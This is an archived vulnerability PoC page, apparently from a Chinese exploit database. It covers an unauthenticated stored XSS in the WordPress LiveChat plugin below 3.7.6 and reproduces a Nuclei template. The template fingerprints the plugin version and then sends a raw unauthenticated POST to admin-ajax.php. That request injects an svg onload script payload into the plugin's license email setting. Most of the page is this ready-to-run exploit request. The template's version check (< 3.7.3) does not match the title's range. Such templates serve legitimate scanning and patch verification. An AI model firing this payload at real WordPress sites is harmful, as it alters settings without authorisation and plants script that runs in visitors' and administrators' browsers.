---
title: 'wp-livechat-stored-xss: WordPress LiveChat < 3.7.6 - Unauthenticated Stored XSS'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress LiveChat
published: '2026-05-19'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-livechat-stored-xss.yaml
biupoc_url: https://poc.biu.life/ti/R4yBF5vHF8IsCd1cmBD9OrP4eAfM83FTfIfhxJUfHDqPmbqqYVWJkpz8mMUeSwdQ0419ItN9FOo-n0CxMgFWRtIr1aay3hQ1ptGgnPDeVJYW7TchtyW9tWuQBuBvya3z5A
references:
- https://wpscan.com/vulnerability/f7251264-798a-4fdb-8436-040542f298fb/
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-livechat-376-unauthenticated-stored-xss_29306
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/25773563041
- https://patchstack.com/database/wordpress/plugin/wp-live-chat-software-for-wordpress/vulnerability/wordpress-livechat-plugin-3-7-2-stored-cross-site-scripting-xss-and-unauthenticated-option-update-reset-vulnerabilities
- https://s4e.io/tools/wordpress-livechat-376-unauthenticated-stored-xss-8977
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-livechat-wp-live-chat-cross-site-scripting-3-7-3/
- https://projectdiscovery.io/nuclei
---

# wp-livechat-stored-xss: WordPress LiveChat < 3.7.6 - Unauthenticated Stored XSS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R4yBF5vHF8IsCd1cmBD9OrP4eAfM83FTfIfhxJUfHDqPmbqqYVWJkpz8mMUeSwdQ0419ItN9FOo-n0CxMgFWRtIr1aay3hQ1ptGgnPDeVJYW7TchtyW9tWuQBuBvya3z5A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress LiveChat
- **收录日期**：2026-05-19
- **PoC 状态**：Public

## 描述

WordPress LiveChat plugin before < 3.7.6 lacked CSRF and authorization checks on the option update handler in the LiveChatAdmin constructor. The code ran on any POST to a wp-admin URL without Referer validation, nonce check, or capability verification. This allowed unauthenticated attackers to update plugin settings.

## PoC

```yaml
id: wp-livechat-stored-xss

info:
  name: WordPress LiveChat < 3.7.6 - Unauthenticated Stored XSS
  author: 0x_Akoko
  severity: high
  description: |
    WordPress LiveChat plugin before < 3.7.6 lacked CSRF and authorization checks on the option update handler in the LiveChatAdmin constructor. The code ran on any POST to a wp-admin URL without Referer validation, nonce check, or capability verification. This allowed unauthenticated attackers to update plugin settings.
  reference:
    - https://wpscan.com/plugin/wp-live-chat-software-for-wordpress/
    - https://wordpress.org/plugins/wp-live-chat-software-for-wordpress
  metadata:
    verified: true
    max-request: 2
  tags: wpscan,wp,wp-plugin,wordpress,livechat,xss,stored-xss,unauth

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wp-live-chat-software-for-wordpress/readme.txt"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "LiveChat")'
          - 'compare_versions(version, "< 3.7.3")'
        condition: and
        internal: true

    extractors:
      - type: regex
        name: version
        part: body
        regex:
          - '(?i)Stable tag:\s*([\w.]+)'
        group: 1
        internal: true

  - raw:
      - |
        POST /wp-admin/admin-ajax.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        licenseNumber=42&licenseEmail=%22%3E%3Csvg%2Fonload%3Dalert(document.domain)%3E

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
          - 400
        condition: or

      - type: word
        part: body
        words:
          - "0"
# digest: 4b0a00483046022100cf50c1774739d7cf3fae7fed088faa026489dbdd436cac303e30206b3c659175022100ef95ddb4b907d204e3bf7d55825ab3d5682c0bc0e11f24e6aaa97dfb1d5ccbef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-livechat-stored-xss-wordpress-livechat-3-7-6-unauthenticated-stored-xss.yaml`](../../pocs/2026/2026_wp-livechat-stored-xss-wordpress-livechat-3-7-6-unauthenticated-stored-xss.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-livechat-stored-xss.yaml
- https://wpscan.com/vulnerability/f7251264-798a-4fdb-8436-040542f298fb/
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-livechat-376-unauthenticated-stored-xss_29306
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/25773563041
- https://patchstack.com/database/wordpress/plugin/wp-live-chat-software-for-wordpress/vulnerability/wordpress-livechat-plugin-3-7-2-stored-cross-site-scripting-xss-and-unauthenticated-option-update-reset-vulnerabilities
- https://s4e.io/tools/wordpress-livechat-376-unauthenticated-stored-xss-8977
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-livechat-wp-live-chat-cross-site-scripting-3-7-3/
- https://projectdiscovery.io/nuclei
